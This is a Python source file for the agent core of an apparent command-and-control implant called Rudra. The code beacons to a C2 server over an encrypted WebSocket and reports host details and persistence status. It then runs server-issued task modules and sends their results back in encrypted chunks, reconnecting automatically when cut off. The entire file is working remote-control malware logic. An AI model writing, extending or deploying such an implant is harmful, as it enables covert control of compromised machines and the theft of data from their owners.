"""Rudra agent core: C2 session loop.

Connects to the server WebSocket, performs the plaintext hello/welcome
handshake, derives the AES-GCM session key (X25519 ECDH + HKDF,
docs/PROTOCOL.md section 2), then runs the heartbeat/task/result loop
over encrypted binary frames. Reconnects with backoff on failure.
"""
from __future__ import annotations

import asyncio
import logging
import platform
import time

from websockets.asyncio.client import connect
from websockets.exceptions import ConnectionClosed

from rudra import crypto, protocol as p
from rudra.crypto import SessionCipher
from agent import __version__, capabilities
from agent.state import Identity

log = logging.getLogger("rudra.agent")


class HandshakeRejected(ConnectionClosed):
    """Server rejected the hello (close 4004)."""

    def __init__(self, reason: str):
        super().__init__(recv=None, send=None)
        self.reason = reason


class Agent:
    def __init__(self, identity: Identity, state_dir: str = "."):
        self.identity = identity
        self.chunk_size = p.DEFAULT_CHUNK_SIZE
        self.heartbeat_ms = p.DEFAULT_HEARTBEAT_MS
        self.started_at = time.time()
        self.tasks_done = 0
        self.tasks_failed = 0
        self.last_heartbeat_ms = 0
        self._stop = asyncio.Event()
        self.ctx = {
            "identity": identity,
            "tasks_done": 0,
            "tasks_failed": 0,
            "last_heartbeat_ms": 0,
            "chunk_size": self.chunk_size,
            "log": lambda level, msg: log.log(
                logging.getLevelName(level.upper()), msg),
        }

    # ------------------------------------------------------------------
    def stop(self) -> None:
        self._stop.set()

    async def run_forever(self) -> None:
        backoff = 1.0
        while not self._stop.is_set():
            try:
                await self._session()
                backoff = 1.0
            except ConnectionClosed:
                log.info("c2 connection closed; reconnecting")
            except asyncio.CancelledError:
                raise
            except Exception:
                log.exception("c2 session failed")
            if self._stop.is_set():
                break
            try:
                await asyncio.wait_for(self._stop.wait(), timeout=backoff)
            except asyncio.TimeoutError:
                pass
            backoff = min(backoff * 2, 30.0)

    # ------------------------------------------------------------------
    async def _session(self) -> None:
        async with connect(self.identity.c2_url, max_size=2 ** 20,
                           ping_interval=20) as ws:
            ws_priv = p.b64d(self.identity.agent_priv)
            hello_nonce = crypto.random_nonce()
            welcome = await self._handshake(ws, hello_nonce)
            server_pub = p.b64d(welcome["server_pub"])
            # PROTOCOL.md section 2: salt = agent_nonce (sent in hello) ||
            # server_nonce (returned in welcome)
            salt = hello_nonce + p.b64d(welcome["server_nonce"])
            shared = crypto.ecdh_shared(ws_priv, server_pub)
            key = crypto.derive_session_key(shared, salt)
            cipher = SessionCipher(key)
            self.chunk_size = int(welcome.get("config", {})
                                  .get("chunk_size", p.DEFAULT_CHUNK_SIZE))
            self.heartbeat_ms = int(welcome.get(
                "heartbeat_ms", p.DEFAULT_HEARTBEAT_MS))
            self.ctx["chunk_size"] = self.chunk_size

            hb_s = self.heartbeat_ms / 1000.0
            hb_task = asyncio.create_task(self._heartbeat_loop(ws, cipher,
                                                               hb_s))
            try:
                await self._send(ws, cipher, p.Envelope(
                    type=p.M_PERSIST,
                    payload={
                        "installed": self.identity.persist_installed,
                        "state_file": str(self.identity.state_path),
                        "boot_count": self.identity.boot_count,
                    }))
                await self._send(ws, cipher, p.Envelope(
                    type=p.M_MODULE_LIST_REQ))
                log.info("session established (heartbeat %.1fs)", hb_s)
                await self._recv_loop(ws, cipher)
            finally:
                hb_task.cancel()

    async def _handshake(self, ws, hello_nonce: bytes) -> dict:
        hello = {
            "type": p.HS_HELLO,
            "agent_key": self.identity.agent_key,
            "agent_id": self.identity.agent_id,
            "nonce": p.b64e(hello_nonce),
            "version": "1.0.0",
            "platform": "python",
            "app_version": __version__,
            "device": {
                "model": platform.machine(),
                "os": platform.system(),
                "os_version": platform.release(),
            },
        }
        await ws.send(p.encode_handshake(hello))
        reply = await ws.recv()
        if isinstance(reply, (bytes, bytearray)):
            reply = reply.decode("utf-8")
        obj = p.decode_handshake(reply)
        if obj.get("type") == p.HS_REJECT:
            raise HandshakeRejected(obj.get("reason", "unknown"))
        if obj.get("type") != p.HS_WELCOME:
            raise HandshakeRejected("bad_welcome")
        return obj

    # ------------------------------------------------------------------
    async def _send(self, ws, cipher, env: p.Envelope) -> None:
        await ws.send(cipher.seal(env.to_json()))

    async def _recv_loop(self, ws, cipher) -> None:
        while True:
            raw = await ws.recv()
            if isinstance(raw, str):
                log.warning("unexpected text frame after handshake")
                continue
            try:
                env = p.Envelope.from_json(cipher.open(raw))
            except Exception as e:
                log.warning("bad frame: %s", e)
                continue
            await self._handle(ws, cipher, env)

    async def _handle(self, ws, cipher, env: p.Envelope) -> None:
        if env.type == p.M_TASK:
            asyncio.create_task(self._run_task(ws, cipher, env))
        elif env.type == p.M_ACK:
            pass
        elif env.type == p.M_MODULE_LIST:
            self.ctx["server_modules"] = env.payload.get("modules", [])
        elif env.type == p.M_AGENT_REBOOT:
            await self._send(ws, cipher, p.make_ack(env.id))
        else:
            await self._send(ws, cipher, p.make_ack(
                env.id, code=p.ACK_ERROR,
                message=f"agent: unknown type {env.type}"))

    # ------------------------------------------------------------------
    async def _run_task(self, ws, cipher, env: p.Envelope) -> None:
        pl = env.payload
        task_id = pl["task_id"]
        module = pl["module"]
        params = pl.get("params") or {}
        ttl_ms = int(pl.get("ttl_ms", p.DEFAULT_TTL_MS))
        log.info("task %s: %s %s", task_id[:8], module, params)

        deadline = time.time() + ttl_ms / 1000.0
        try:
            result = await asyncio.wait_for(
                asyncio.to_thread(capabilities.execute, module, params,
                                  self.ctx),
                timeout=ttl_ms / 1000.0)
        except asyncio.TimeoutError:
            result = {"status": p.S_TIMEOUT, "code": "ttl",
                      "meta": {"ttl_ms": ttl_ms}, "data": None}
        except Exception as e:
            result = {"status": p.S_ERROR, "code": "crash",
                      "meta": {"error": f"{type(e).__name__}: {e}"},
                      "data": None}

        if result["status"] == p.S_OK:
            self.tasks_done += 1
        else:
            self.tasks_failed += 1
        self.ctx["tasks_done"] = self.tasks_done
        self.ctx["tasks_failed"] = self.tasks_failed

        meta = {k: v for k, v in result.items()
                if k not in ("status", "code", "data")}
        payload, chunks = p.build_result(
            task_id, result["status"], result.get("code"), meta,
            result.get("data"), self.chunk_size)
        try:
            await self._send(ws, cipher, p.Envelope(
                type=p.M_TASK_RESULT, payload=payload))
            for seq, part in chunks:
                await self._send(ws, cipher, p.Envelope(
                    type=p.M_CHUNK,
                    payload={"task_id": task_id, "seq": seq,
                             "total": len(chunks),
                             "data_b64": p.b64e(part)}))
            log.info("task %s: %s%s", task_id[:8], result["status"],
                     f" ({len(chunks)} chunks)" if chunks else "")
        except ConnectionClosed:
            raise

    # ------------------------------------------------------------------
    async def _heartbeat_loop(self, ws, cipher, interval: float) -> None:
        while True:
            await asyncio.sleep(interval)
            try:
                await self._send(ws, cipher, p.Envelope(
                    type=p.M_HEARTBEAT,
                    payload={
                        "battery": None,
                        "network": "ethernet",
                        "uptime_s": round(time.time() - self.started_at, 1),
                        "tasks_pending": 0,
                        "state": "idle",
                    }))
                self.last_heartbeat_ms = p.now_ms()
                self.ctx["last_heartbeat_ms"] = self.last_heartbeat_ms
            except ConnectionClosed:
                raise
